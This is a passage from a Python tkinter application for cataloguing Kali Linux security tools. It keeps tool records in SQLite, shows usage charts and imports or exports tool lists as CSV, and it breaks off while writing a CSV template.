#!/usr/bin/env python3
import tkinter as tk
from tkinter import ttk, messagebox, filedialog, scrolledtext
import sqlite3
import json
import csv
import os
import subprocess
import sys
import threading
from datetime import datetime
import requests
from packaging import version
import matplotlib.pyplot as plt
from matplotlib.backends.backend_tkagg import FigureCanvasTkAgg
import re

class KaliToolManager:
    def __init__(self, root):
        self.root = root
        self.root.title("Kali Linux Tool Management System")
        self.root.geometry("1400x900")
        self.root.configure(bg='#1e1e1e')
        
        # Set dark theme
        self.set_dark_theme()
        
        # Initialize database
        self.init_database()
        
        # Tool categories specific to Kali Linux
        self.kali_categories = [
            "Information Gathering",
            "Vulnerability Analysis", 
            "Wireless Attacks",
            "Web Application Analysis",
            "Exploitation Tools",
            "Forensics Tools",
            "Sniffing & Spoofing",
            "Password Attacks",
            "Reverse Engineering",
            "Hardware Hacking",
            "Reporting Tools",
            "Social Engineering Tools"
        ]
        
        # Tool status options
        self.tool_statuses = [
            "Installed",
            "Not Installed", 
            "Update Available",
            "Broken Installation",
            "Custom Build"
        ]
        
        # Create GUI
        self.create_gui()
        
        # Load initial data
        self.load_tools()
        self.load_installed_tools()
        self.update_stats()

    def set_dark_theme(self):
        """Set dark theme for the application"""
        style = ttk.Style()
        style.theme_use('clam')
        
        # Configure colors
        bg_color = '#1e1e1e'
        fg_color = '#ffffff'
        accent_color = '#007acc'
        
        style.configure('.', background=bg_color, foreground=fg_color, fieldbackground=bg_color)
        style.configure('TFrame', background=bg_color)
        style.configure('TLabel', background=bg_color, foreground=fg_color)
        style.configure('TButton', background=accent_color, foreground=fg_color)
        style.configure('Treeview', background=bg_color, foreground=fg_color, fieldbackground=bg_color)
        style.configure('Treeview.Heading', background='#2d2d30', foreground=fg_color)
        style.map('Treeview', background=[('selected', accent_color)])

    def init_database(self):
        """Initialize SQLite database for Kali tools"""
        self.conn = sqlite3.connect('kali_tool_manager.db')
        self.cursor = self.conn.cursor()
        
        # Create tools table
        self.cursor.execute('''
            CREATE TABLE IF NOT EXISTS kali_tools (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                name TEXT NOT NULL UNIQUE,
                category TEXT NOT NULL,
                package_name TEXT,
                status TEXT DEFAULT 'Not Installed',
                version TEXT,
                latest_version TEXT,
                description TEXT,
                command TEXT,
                installation_date DATE,
                last_used DATE,
                usage_count INTEGER DEFAULT 0,
                custom_notes TEXT,
                risk_level TEXT DEFAULT 'Medium',
                dependencies TEXT
            )
        ''')
        
        # Create usage history table
        self.cursor.execute('''
            CREATE TABLE IF NOT EXISTS tool_usage (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                tool_id INTEGER,
                usage_time DATETIME,
                command_used TEXT,
                success BOOLEAN,
                output_file TEXT,
                FOREIGN KEY (tool_id) REFERENCES kali_tools (id)
            )
        ''')
        
        self.conn.commit()

    def create_gui(self):
        """Create the main GUI interface"""
        # Create main frame
        main_frame = ttk.Frame(self.root)
        main_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        # Create notebook for tabs
        self.notebook = ttk.Notebook(main_frame)
        self.notebook.pack(fill=tk.BOTH, expand=True)
        
        # Create tabs
        self.create_dashboard_tab()
        self.create_tool_manager_tab()
        self.create_quick_launch_tab()
        self.create_installation_tab()
        self.create_usage_analytics_tab()
        self.create_cheat_sheets_tab()
        self.create_settings_tab()

    def create_dashboard_tab(self):
        """Create dashboard tab with Kali-specific metrics"""
        dashboard_frame = ttk.Frame(self.notebook)
        self.notebook.add(dashboard_frame, text="📊 Dashboard")
        
        # Header with quick actions
        header_frame = ttk.Frame(dashboard_frame)
        header_frame.pack(fill=tk.X, padx=5, pady=5)
        
        ttk.Button(header_frame, text="Update Tool Database", 
                  command=self.update_tool_database).pack(side=tk.LEFT, padx=5)
        ttk.Button(header_frame, text="Scan Installed Tools", 
                  command=self.scan_installed_tools).pack(side=tk.LEFT, padx=5)
        ttk.Button(header_frame, text="Check for Updates", 
                  command=self.check_updates).pack(side=tk.LEFT, padx=5)
        
        # Statistics frame
        stats_frame = ttk.LabelFrame(dashboard_frame, text="Quick Statistics", padding=10)
        stats_frame.pack(fill=tk.X, padx=5, pady=5)
        
        # Statistics in grid
        self.total_tools_label = ttk.Label(stats_frame, text="Total Tools: 0", font=('Arial', 11))
        self.total_tools_label.grid(row=0, column=0, padx=15, pady=5, sticky=tk.W)
        
        self.installed_tools_label = ttk.Label(stats_frame, text="Installed: 0", font=('Arial', 11))
        self.installed_tools_label.grid(row=0, column=1, padx=15, pady=5, sticky=tk.W)
        
        self.update_available_label = ttk.Label(stats_frame, text="Updates Available: 0", font=('Arial', 11))
        self.update_available_label.grid(row=0, column=2, padx=15, pady=5, sticky=tk.W)
        
        self.most_used_label = ttk.Label(stats_frame, text="Most Used: N/A", font=('Arial', 11))
        self.most_used_label.grid(row=0, column=3, padx=15, pady=5, sticky=tk.W)
        
        # Charts frame
        charts_frame = ttk.LabelFrame(dashboard_frame, text="Tool Analytics", padding=10)
        charts_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # Create charts
        self.create_kali_charts(charts_frame)

    def create_tool_manager_tab(self):
        """Create tool management tab"""
        tool_frame = ttk.Frame(self.notebook)
        self.notebook.add(tool_frame, text="🛠️ Tool Manager")
        
        # Split into left and right panes
        paned_window = ttk.PanedWindow(tool_frame, orient=tk.HORIZONTAL)
        paned_window.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # Left pane - Tool list with filter
        left_frame = ttk.Frame(paned_window)
        paned_window.add(left_frame, weight=1)
        
        # Filter frame
        filter_frame = ttk.Frame(left_frame)
        filter_frame.pack(fill=tk.X, padx=5, pady=5)
        
        ttk.Label(filter_frame, text="Category:").pack(side=tk.LEFT, padx=5)
        self.category_filter = ttk.Combobox(filter_frame, values=["All"] + self.kali_categories, width=20)
        self.category_filter.pack(side=tk.LEFT, padx=5)
        self.category_filter.set("All")
        self.category_filter.bind('<<ComboboxSelected>>', self.filter_tools)
        
        ttk.Label(filter_frame, text="Status:").pack(side=tk.LEFT, padx=5)
        self.status_filter = ttk.Combobox(filter_frame, values=["All"] + self.tool_statuses, width=15)
        self.status_filter.pack(side=tk.LEFT, padx=5)
        self.status_filter.set("All")
        self.status_filter.bind('<<ComboboxSelected>>', self.filter_tools)
        
        ttk.Button(filter_frame, text="Clear Filters", 
                  command=self.clear_filters).pack(side=tk.LEFT, padx=10)
        
        # Tools treeview
        tree_frame = ttk.Frame(left_frame)
        tree_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        columns = ("ID", "Name", "Category", "Status", "Version", "Usage")
        self.tools_tree = ttk.Treeview(tree_frame, columns=columns, show="headings", height=20)
        
        for col in columns:
            self.tools_tree.heading(col, text=col)
            self.tools_tree.column(col, width=100)
        
        self.tools_tree.column("Name", width=200)
        self.tools_tree.column("Category", width=150)
        
        # Scrollbar
        scrollbar = ttk.Scrollbar(tree_frame, orient=tk.VERTICAL, command=self.tools_tree.yview)
        scrollbar.pack(side=tk.RIGHT, fill=tk.Y)
        self.tools_tree.configure(yscrollcommand=scrollbar.set)
        self.tools_tree.pack(fill=tk.BOTH, expand=True)
        
        # Bind selection
        self.tools_tree.bind("<<TreeviewSelect>>", self.on_tool_select)
        
        # Right pane - Tool details and actions
        right_frame = ttk.Frame(paned_window)
        paned_window.add(right_frame, weight=1)
        
        # Tool details frame
        details_frame = ttk.LabelFrame(right_frame, text="Tool Details", padding=10)
        details_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # Tool details form
        ttk.Label(details_frame, text="Tool Name:").grid(row=0, column=0, padx=5, pady=5, sticky=tk.W)
        self.name_entry = ttk.Entry(details_frame, width=30)
        self.name_entry.grid(row=0, column=1, padx=5, pady=5, sticky=tk.EW)
        
        ttk.Label(details_frame, text="Package Name:").grid(row=1, column=0, padx=5, pady=5, sticky=tk.W)
        self.package_entry = ttk.Entry(details_frame, width=30)
        self.package_entry.grid(row=1, column=1, padx=5, pady=5, sticky=tk.EW)
        
        ttk.Label(details_frame, text="Category:").grid(row=2, column=0, padx=5, pady=5, sticky=tk.W)
        self.category_combo = ttk.Combobox(details_frame, values=self.kali_categories, width=28)
        self.category_combo.grid(row=2, column=1, padx=5, pady=5, sticky=tk.EW)
        
        ttk.Label(details_frame, text="Status:").grid(row=3, column=0, padx=5, pady=5, sticky=tk.W)
        self.status_combo = ttk.Combobox(details_frame, values=self.tool_statuses, width=28)
        self.status_combo.grid(row=3, column=1, padx=5, pady=5, sticky=tk.EW)
        
        ttk.Label(details_frame, text="Command:").grid(row=4, column=0, padx=5, pady=5, sticky=tk.W)
        self.command_entry = ttk.Entry(details_frame, width=30)
        self.command_entry.grid(row=4, column=1, padx=5, pady=5, sticky=tk.EW)
        
        ttk.Label(details_frame, text="Risk Level:").grid(row=5, column=0, padx=5, pady=5, sticky=tk.W)
        self.risk_combo = ttk.Combobox(details_frame, values=["Low", "Medium", "High", "Critical"], width=28)
        self.risk_combo.grid(row=5, column=1, padx=5, pady=5, sticky=tk.EW)
        
        ttk.Label(details_frame, text="Description:").grid(row=6, column=0, padx=5, pady=5, sticky=tk.W)
        self.desc_text = scrolledtext.ScrolledText(details_frame, width=30, height=4)
        self.desc_text.grid(row=6, column=1, padx=5, pady=5, sticky=tk.EW)
        
        ttk.Label(details_frame, text="Notes:").grid(row=7, column=0, padx=5, pady=5, sticky=tk.W)
        self.notes_text = scrolledtext.ScrolledText(details_frame, width=30, height=3)
        self.notes_text.grid(row=7, column=1, padx=5, pady=5, sticky=tk.EW)
        
        # Action buttons
        button_frame = ttk.Frame(details_frame)
        button_frame.grid(row=8, column=0, columnspan=2, pady=10)
        
        ttk.Button(button_frame, text="Add Tool", command=self.add_tool).pack(side=tk.LEFT, padx=5)
        ttk.Button(button_frame, text="Update Tool", command=self.update_tool).pack(side=tk.LEFT, padx=5)
        ttk.Button(button_frame, text="Delete Tool", command=self.delete_tool).pack(side=tk.LEFT, padx=5)
        ttk.Button(button_frame, text="Clear Form", command=self.clear_form).pack(side=tk.LEFT, padx=5)
        
        # Quick actions frame
        actions_frame = ttk.LabelFrame(right_frame, text="Quick Actions", padding=10)
        actions_frame.pack(fill=tk.X, padx=5, pady=5)
        
        action_buttons = [
            ("Install Tool", self.install_tool),
            ("Launch Tool", self.launch_tool),
            ("Check Version", self.check_tool_version),
            ("View Man Page", self.view_man_page),
            ("Update Tool", self.update_single_tool)
        ]
        
        for text, command in action_buttons:
            ttk.Button(actions_frame, text=text, command=command).pack(side=tk.LEFT, padx=2)

    def create_quick_launch_tab(self):
        """Create quick launch tab for frequently used tools"""
        launch_frame = ttk.Frame(self.notebook)
        self.notebook.add(launch_frame, text="🚀 Quick Launch")
        
        # Favorite tools section
        fav_frame = ttk.LabelFrame(launch_frame, text="Favorite Tools", padding=10)
        fav_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # Quick command section
        cmd_frame = ttk.LabelFrame(launch_frame, text="Quick Command", padding=10)
        cmd_frame.pack(fill=tk.X, padx=5, pady=5)
        
        ttk.Label(cmd_frame, text="Command:").pack(side=tk.LEFT, padx=5)
        self.quick_cmd_entry = ttk.Entry(cmd_frame, width=50)
        self.quick_cmd_entry.pack(side=tk.LEFT, padx=5, fill=tk.X, expand=True)
        
        ttk.Button(cmd_frame, text="Execute", command=self.execute_quick_command).pack(side=tk.LEFT, padx=5)
        ttk.Button(cmd_frame, text="Terminal", command=self.open_terminal).pack(side=tk.LEFT, padx=5)
        
        # Output frame
        output_frame = ttk.LabelFrame(launch_frame, text="Command Output", padding=10)
        output_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        self.output_text = scrolledtext.ScrolledText(output_frame, height=15)
        self.output_text.pack(fill=tk.BOTH, expand=True)

    def create_installation_tab(self):
        """Create installation management tab"""
        install_frame = ttk.Frame(self.notebook)
        self.notebook.add(install_frame, text="📦 Installation")
        
        # Installation controls
        controls_frame = ttk.Frame(install_frame)
        controls_frame.pack(fill=tk.X, padx=5, pady=5)
        
        ttk.Button(controls_frame, text="Scan System for Tools", 
                  command=self.scan_installed_tools).pack(side=tk.LEFT, padx=5)
        ttk.Button(controls_frame, text="Install Selected", 
                  command=self.install_selected_tools).pack(side=tk.LEFT, padx=5)
        ttk.Button(controls_frame, text="Update All", 
                  command=self.update_all_tools).pack(side=tk.LEFT, padx=5)
        
        # Tools to install
        install_list_frame = ttk.LabelFrame(install_frame, text="Tools Available for Installation", padding=10)
        install_list_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        self.install_tree = ttk.Treeview(install_list_frame, columns=("Name", "Category", "Status", "Action"), show="headings", height=15)
        
        for col in ["Name", "Category", "Status", "Action"]:
            self.install_tree.heading(col, text=col)
            self.install_tree.column(col, width=150)
        
        self.install_tree.pack(fill=tk.BOTH, expand=True)

    def create_usage_analytics_tab(self):
        """Create usage analytics tab"""
        analytics_frame = ttk.Frame(self.notebook)
        self.notebook.add(analytics_frame, text="📈 Analytics")
        
        # Usage statistics
        stats_frame = ttk.LabelFrame(analytics_frame, text="Usage Statistics", padding=10)
        stats_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # Most used tools
        ttk.Label(stats_frame, text="Most Frequently Used Tools:", font=('Arial', 12)).pack(anchor=tk.W, pady=5)
        
        self.most_used_list = tk.Listbox(stats_frame, height=8)
        self.most_used_list.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # Usage charts will be implemented here

    def create_cheat_sheets_tab(self):
        """Create cheat sheets tab for common tools"""
        cheat_frame = ttk.Frame(self.notebook)
        self.notebook.add(cheat_frame, text="📋 Cheat Sheets")
        
        # Common tools cheat sheets
        cheat_text = scrolledtext.ScrolledText(cheat_frame, width=100, height=30)
        cheat_text.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        # Add common cheat sheets
        cheats = self.get_common_cheat_sheets()
        cheat_text.insert(tk.END, cheats)
        cheat_text.config(state=tk.DISABLED)

    def create_settings_tab(self):
        """Create settings tab"""
        settings_frame = ttk.Frame(self.notebook)
        self.notebook.add(settings_frame, text="⚙️ Settings")
        
        ttk.Label(settings_frame, text="Database Operations:", font=('Arial', 12)).pack(anchor=tk.W, pady=10)
        
        ttk.Button(settings_frame, text="Backup Database", 
                  command=self.backup_database).pack(pady=5)
        ttk.Button(settings_frame, text="Restore Database", 
                  command=self.restore_database).pack(pady=5)
        ttk.Button(settings_frame, text="Import Kali Tool List", 
                  command=self.import_kali_tools).pack(pady=5)
        ttk.Button(settings_frame, text="Import Tools from CSV", 
                  command=self.import_tools_from_csv).pack(pady=5)
        ttk.Button(settings_frame, text="Generate CSV Template", 
                  command=self.generate_csv_template).pack(pady=5)
        ttk.Button(settings_frame, text="Export Tool List", 
                  command=self.export_tool_list).pack(pady=5)
        ttk.Button(settings_frame, text="Generate Kali 2025.2 Tools CSV", 
                  command=self.generate_kali_tools_csv).pack(pady=5)

    def create_kali_charts(self, parent):
        """Create Kali-specific charts"""
        try:
            fig, ((ax1, ax2), (ax3, ax4)) = plt.subplots(2, 2, figsize=(12, 8))
            fig.patch.set_facecolor('#1e1e1e')
            
            # Tool distribution by category
            self.cursor.execute("SELECT category, COUNT(*) FROM kali_tools GROUP BY category")
            categories_data = self.cursor.fetchall()
            
            if categories_data:
                categories, counts = zip(*categories_data)
                ax1.pie(counts, labels=categories, autopct='%1.1f%%', textprops={'color': 'white'})
                ax1.set_title('Tools by Category', color='white')
            
            # Installation status
            self.cursor.execute("SELECT status, COUNT(*) FROM kali_tools GROUP BY status")
            status_data = self.cursor.fetchall()
            
            if status_data:
                statuses, counts = zip(*status_data)
                ax2.bar(statuses, counts, color=['#ff6b6b', '#51cf66', '#fcc419', '#cc5de8', '#339af0'])
                ax2.set_title('Installation Status', color='white')
                ax2.tick_params(axis='x', rotation=45, colors='white')
                ax2.tick_params(axis='y', colors='white')
            
            # Set dark background for all axes
            for ax in [ax1, ax2, ax3, ax4]:
                ax.set_facecolor('#2d2d30')
                ax.title.set_color('white')
            
            # Embed in tkinter
            canvas = FigureCanvasTkAgg(fig, parent)
            canvas.draw()
            canvas.get_tk_widget().pack(fill=tk.BOTH, expand=True)
            
        except Exception as e:
            print(f"Chart error: {e}")

    # Core functionality methods
    def add_tool(self):
        """Add a new Kali tool to the database"""
        try:
            name = self.name_entry.get().strip()
            package_name = self.package_entry.get().strip()
            category = self.category_combo.get().strip()
            status = self.status_combo.get().strip()
            command = self.command_entry.get().strip()
            risk_level = self.risk_combo.get().strip()
            description = self.desc_text.get(1.0, tk.END).strip()
            notes = self.notes_text.get(1.0, tk.END).strip()
            
            if not name or not category:
                messagebox.showerror("Error", "Tool name and category are required")
                return
            
            self.cursor.execute('''
                INSERT INTO kali_tools 
                (name, package_name, category, status, command, risk_level, description, custom_notes)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            ''', (name, package_name, category, status, command, risk_level, description, notes))
            
            self.conn.commit()
            self.load_tools()
            self.clear_form()
            self.update_stats()
            messagebox.showinfo("Success", "Tool added successfully")
            
        except sqlite3.IntegrityError:
            messagebox.showerror("Error", "A tool with this name already exists")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to add tool: {str(e)}")

    def update_tool(self):
        """Update selected tool"""
        selection = self.tools_tree.selection()
        if not selection:
            messagebox.showerror("Error", "Please select a tool to update")
            return
        
        try:
            tool_id = self.tools_tree.item(selection[0])['values'][0]
            name = self.name_entry.get().strip()
            package_name = self.package_entry.get().strip()
            category = self.category_combo.get().strip()
            status = self.status_combo.get().strip()
            command = self.command_entry.get().strip()
            risk_level = self.risk_combo.get().strip()
            description = self.desc_text.get(1.0, tk.END).strip()
            notes = self.notes_text.get(1.0, tk.END).strip()
            
            self.cursor.execute('''
                UPDATE kali_tools 
                SET name=?, package_name=?, category=?, status=?, command=?, risk_level=?, description=?, custom_notes=?
                WHERE id=?
            ''', (name, package_name, category, status, command, risk_level, description, notes, tool_id))
            
            self.conn.commit()
            self.load_tools()
            self.clear_form()
            self.update_stats()
            messagebox.showinfo("Success", "Tool updated successfully")
            
        except Exception as e:
            messagebox.showerror("Error", f"Failed to update tool: {str(e)}")

    def delete_tool(self):
        """Delete selected tool"""
        selection = self.tools_tree.selection()
        if not selection:
            messagebox.showerror("Error", "Please select a tool to delete")
            return
        
        if messagebox.askyesno("Confirm", "Are you sure you want to delete this tool?"):
            try:
                tool_id = self.tools_tree.item(selection[0])['values'][0]
                self.cursor.execute("DELETE FROM kali_tools WHERE id=?", (tool_id,))
                self.conn.commit()
                self.load_tools()
                self.clear_form()
                self.update_stats()
                messagebox.showinfo("Success", "Tool deleted successfully")
            except Exception as e:
                messagebox.showerror("Error", f"Failed to delete tool: {str(e)}")

    def load_tools(self):
        """Load tools into the treeview"""
        for item in self.tools_tree.get_children():
            self.tools_tree.delete(item)
        
        query = "SELECT id, name, category, status, version, usage_count FROM kali_tools"
        params = []
        
        # Apply filters
        category_filter = self.category_filter.get()
        status_filter = self.status_filter.get()
        
        if category_filter != "All" or status_filter != "All":
            query += " WHERE"
            conditions = []
            
            if category_filter != "All":
                conditions.append(" category = ?")
                params.append(category_filter)
            
            if status_filter != "All":
                conditions.append(" status = ?")
                params.append(status_filter)
            
            query += " AND".join(conditions)
        
        query += " ORDER BY name"
        
        self.cursor.execute(query, params)
        tools = self.cursor.fetchall()
        
        for tool in tools:
            self.tools_tree.insert("", tk.END, values=tool)

    def on_tool_select(self, event):
        """Handle tool selection"""
        selection = self.tools_tree.selection()
        if selection:
            tool_id = self.tools_tree.item(selection[0])['values'][0]
            self.load_tool_details(tool_id)

    def load_tool_details(self, tool_id):
        """Load detailed information for selected tool"""
        self.cursor.execute("SELECT * FROM kali_tools WHERE id=?", (tool_id,))
        tool = self.cursor.fetchone()
        
        if tool:
            self.name_entry.delete(0, tk.END)
            self.name_entry.insert(0, tool[1])
            
            self.package_entry.delete(0, tk.END)
            self.package_entry.insert(0, tool[2] or "")
            
            self.category_combo.set(tool[3])
            self.status_combo.set(tool[4])
            self.command_entry.delete(0, tk.END)
            self.command_entry.insert(0, tool[8] or "")
            self.risk_combo.set(tool[14] or "Medium")
            
            self.desc_text.delete(1.0, tk.END)
            self.desc_text.insert(1.0, tool[7] or "")
            
            self.notes_text.delete(1.0, tk.END)
            self.notes_text.insert(1.0, tool[13] or "")

    def clear_form(self):
        """Clear all form fields"""
        self.name_entry.delete(0, tk.END)
        self.package_entry.delete(0, tk.END)
        self.category_combo.set("")
        self.status_combo.set("Not Installed")
        self.command_entry.delete(0, tk.END)
        self.risk_combo.set("Medium")
        self.desc_text.delete(1.0, tk.END)
        self.notes_text.delete(1.0, tk.END)

    def filter_tools(self, event=None):
        """Filter tools based on category and status"""
        self.load_tools()

    def clear_filters(self):
        """Clear all filters"""
        self.category_filter.set("All")
        self.status_filter.set("All")
        self.load_tools()

    def update_stats(self):
        """Update dashboard statistics"""
        try:
            # Total tools
            self.cursor.execute("SELECT COUNT(*) FROM kali_tools")
            total_tools = self.cursor.fetchone()[0]
            
            # Installed tools
            self.cursor.execute("SELECT COUNT(*) FROM kali_tools WHERE status='Installed'")
            installed_tools = self.cursor.fetchone()[0]
            
            # Update available
            self.cursor.execute("SELECT COUNT(*) FROM kali_tools WHERE status='Update Available'")
            update_available = self.cursor.fetchone()[0]
            
            # Most used tool
            self.cursor.execute("SELECT name FROM kali_tools ORDER BY usage_count DESC LIMIT 1")
            most_used = self.cursor.fetchone()
            most_used_name = most_used[0] if most_used else "N/A"
            
            # Update labels
            self.total_tools_label.config(text=f"Total Tools: {total_tools}")
            self.installed_tools_label.config(text=f"Installed: {installed_tools}")
            self.update_available_label.config(text=f"Updates Available: {update_available}")
            self.most_used_label.config(text=f"Most Used: {most_used_name}")
            
        except Exception as e:
            print(f"Error updating stats: {e}")

    # CSV Import/Export functionality
    def import_tools_from_csv(self):
        """Import tools from CSV file with enhanced validation and delimiter detection"""
        try:
            filename = filedialog.askopenfilename(
                title="Select CSV file to import",
                filetypes=[("CSV files", "*.csv"), ("Text files", "*.txt"), ("All files", "*.*")]
            )

            if not filename:
                return

            # Read the file content first
            with open(filename, 'r', encoding='utf-8') as file:
                content = file.read()

            # If file is empty
            if not content.strip():
                messagebox.showerror("Error", "The selected file is empty")
                return

            # Try different encodings if UTF-8 fails
            encodings = ['utf-8', 'latin-1', 'iso-8859-1', 'cp1252']

            for encoding in encodings:
                try:
                    with open(filename, 'r', encoding=encoding) as file:
                        content = file.read()
                        break
                except UnicodeDecodeError:
                    continue
            else:
                messagebox.showerror("Error", "Could not read the file with supported encodings")
                return

            # Try to detect delimiter with multiple approaches
            delimiter = self.detect_csv_delimiter(content)

            if not delimiter:
                messagebox.showerror("Error",
                                     "Could not detect CSV delimiter. Please ensure the file is properly formatted.\n"
                                     "Supported delimiters: comma (,), semicolon (;), tab, pipe (|)")
                return

            # Now read the file with the detected delimiter
            with open(filename, 'r', encoding=encoding) as file:
                # Try to detect if there's a header
                try:
                    sniffer = csv.Sniffer()
                    sample = file.read(1024)
                    file.seek(0)
                    has_header = sniffer.has_header(sample)
                    file.seek(0)
                except:
                    has_header = True  # Assume there's a header by default

                if has_header:
                    reader = csv.DictReader(file, delimiter=delimiter)
                else:
                    # If no header, use default fieldnames
                    reader = csv.DictReader(file, delimiter=delimiter, fieldnames=[
                        'name', 'package_name', 'category', 'status', 'version',
                        'latest_version', 'description', 'command', 'risk_level', 'dependencies'
                    ])

                imported_count = 0
                skipped_count = 0
                errors = []

                for row_num, row in enumerate(reader, 2 if has_header else 1):
                    try:
                        # Skip empty rows
                        if not any(row.values()):
                            continue

                        # Required fields validation with flexible field names
                        name = self.get_field_value(row, ['name', 'tool_name', 'tool', 'Name', 'Tool Name'])
                        if not name or not name.strip():
                            errors.append(f"Row {row_num}: Missing tool name")
                            skipped_count += 1
                            continue

                        name = name.strip()

                        # Flexible field mapping
                        package_name = self.get_field_value(row, ['package_name', 'package', 'pkg_name', 'Package',
                                                                  'Package Name'], name.lower().replace(' ', '-'))
                        category = self.get_field_value(row, ['category', 'cat', 'Category', 'Tool Category'], 'Other')
                        status = self.get_field_value(row, ['status', 'Status', 'installation_status'], 'Not Installed')
                        version = self.get_field_value(row, ['version', 'Version', 'ver', 'current_version'], '')
                        latest_version = self.get_field_value(row, ['latest_version', 'latest', 'newest_version'],
                                                              version)
                        description = self.get_field_value(row,
                                                           ['description', 'desc', 'Description', 'Tool Description'],
                                                           '')
                        command = self.get_field_value(row, ['command', 'cmd', 'Command', 'Tool Command'], package_name)
                        risk_level = self.get_field_value(row, ['risk_level', 'risk', 'Risk', 'Risk Level'], 'Medium')
                        dependencies = self.get_field_value(row, ['dependencies', 'deps', 'Dependencies'], '')

                        # Clean and validate fields
                        package_name = package_name.strip()
                        category = category.strip()
                        status = status.strip()
                        version = version.strip()
                        latest_version = latest_version.strip()
                        description = description.strip()
                        command = command.strip()
                        risk_level = risk_level.strip()
                        dependencies = dependencies.strip()

                        # Validate category
                        if category not in self.kali_categories and category != 'Other':
                            # Try to find closest match
                            matched_category = self.find_closest_category(category)
                            if matched_category:
                                category = matched_category
                            else:
                                category = 'Other'

                        # Validate status
                        if status not in self.tool_statuses:
                            status = 'Not Installed'

                        # Validate risk level
                        if risk_level not in ['Low', 'Medium', 'High', 'Critical']:
                            risk_level = 'Medium'

                        # Check if tool already exists
                        self.cursor.execute("SELECT id FROM kali_tools WHERE name = ? OR package_name = ?",
                                            (name, package_name))
                        existing = self.cursor.fetchone()

                        if existing:
                            # Update existing tool
                            self.cursor.execute('''
                                UPDATE kali_tools 
                                SET package_name=?, category=?, status=?, version=?, latest_version=?,
                                    description=?, command=?, risk_level=?, dependencies=?
                                WHERE id=?
                            ''', (package_name, category, status, version, latest_version,
                                  description, command, risk_level, dependencies, existing[0]))
                            action = "updated"
                        else:
                            # Insert new tool
                            self.cursor.execute('''
                                INSERT INTO kali_tools 
                                (name, package_name, category, status, version, latest_version,
                                 description, command, risk_level, dependencies)
                                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                            ''', (name, package_name, category, status, version, latest_version,
                                  description, command, risk_level, dependencies))
                            action = "added"

                        imported_count += 1

                        # Show progress for large imports
                        if imported_count % 50 == 0:
                            self.root.update()

                    except Exception as e:
                        error_msg = f"Row {row_num}: {str(e)}"
                        errors.append(error_msg)
                        skipped_count += 1
                        continue

                self.conn.commit()
                self.load_tools()
                self.update_stats()

                # Show results
                result_message = f"Import completed!\n\n{action.capitalize()}: {imported_count} tools\nSkipped: {skipped_count} tools\nDelimiter used: '{delimiter}'"

                if errors:
                    error_log = "\n".join(errors[:10])  # Show first 10 errors
                    if len(errors) > 10:
                        error_log += f"\n... and {len(errors) - 10} more errors"

                    result_message += f"\n\nErrors:\n{error_log}"

                    # Option to save full error log
                    if messagebox.askyesno("Import Errors",
                                           f"{result_message}\n\nSave full error log to file?"):
                        error_filename = filedialog.asksaveasfilename(
                            defaultextension=".txt",
                            filetypes=[("Text files", "*.txt"), ("All files", "*.*")]
                        )
                        if error_filename:
                            with open(error_filename, 'w', encoding='utf-8') as f:
                                f.write("\n".join(errors))

                messagebox.showinfo("Import Results", result_message)

        except Exception as e:
            messagebox.showerror("Import Error", f"Failed to import tools: {str(e)}")

    def detect_csv_delimiter(self, content):
        """Detect CSV delimiter with multiple fallback methods"""
        delimiters = [',', ';', '\t', '|', ':']

        # Method 1: Try csv.Sniffer
        try:
            sniffer = csv.Sniffer()
            dialect = sniffer.sniff(content)
            return dialect.delimiter
        except:
            pass

        # Method 2: Count occurrences of each delimiter in first few lines
        lines = content.split('\n')[:10]  # Check first 10 lines
        delimiter_counts = {delim: 0 for delim in delimiters}

        for line in lines:
            if line.strip():  # Skip empty lines
                for delim in delimiters:
                    delimiter_counts[delim] += line.count(delim)

        # Find the delimiter with the highest count
        max_count = max(delimiter_counts.values())
        if max_count > 0:
            for delim, count in delimiter_counts.items():
                if count == max_count:
                    return delim

        # Method 3: If all else fails, default to comma
        return ','

    def get_field_value(self, row, possible_keys, default=''):
        """Get field value with flexible key names"""
        for key in possible_keys:
            if key in row and row[key] is not None:
                value = str(row[key]).strip()
                if value:
                    return value
        return default

    def find_closest_category(self, input_category):
        """Find the closest matching category from available categories"""
        input_category_lower = input_category.lower()

        # Direct matches
        for category in self.kali_categories:
            if input_category_lower == category.lower():
                return category

        # Partial matches
        for category in self.kali_categories:
            if input_category_lower in category.lower() or category.lower() in input_category_lower:
                return category

        # Keyword matches
        category_keywords = {
            'info': 'Information Gathering',
            'recon': 'Information Gathering',
            'vuln': 'Vulnerability Analysis',
            'wireless': 'Wireless Attacks',
            'web': 'Web Application Analysis',
            'exploit': 'Exploitation Tools',
            'forensic': 'Forensics Tools',
            'sniff': 'Sniffing & Spoofing',
            'password': 'Password Attacks',
            'reverse': 'Reverse Engineering',
            'hardware': 'Hardware Hacking',
            'report': 'Reporting Tools',
            'social': 'Social Engineering Tools'
        }

        for keyword, category in category_keywords.items():
            if keyword in input_category_lower:
                return category

        return None

    def generate_csv_template(self):
        """Generate a robust CSV template for tool imports with multiple delimiter options"""
        try:
            filename = filedialog.asksaveasfilename(
                title="Save CSV Template",
                defaultextension=".csv",
                filetypes=[
                    ("CSV files (comma)", "*.csv"),
                    ("CSV files (semicolon)", "*.csv"),
                    ("Text files", "*.txt"),
                    ("All files", "*.*")
                ]
            )

            if not filename:
                return

            # Ask user for preferred delimiter
            delimiter = self.ask_for_delimiter()
            if delimiter is None:
                return

            with open(filename, 'w', newline='', encoding='utf-8') as csvfile:
                fieldnames = [
                    'name', 'package_name', 'category', 'status', 'version',
                    'latest_version', 'description', 'command', 'risk_level', 'dependencies'
                ]

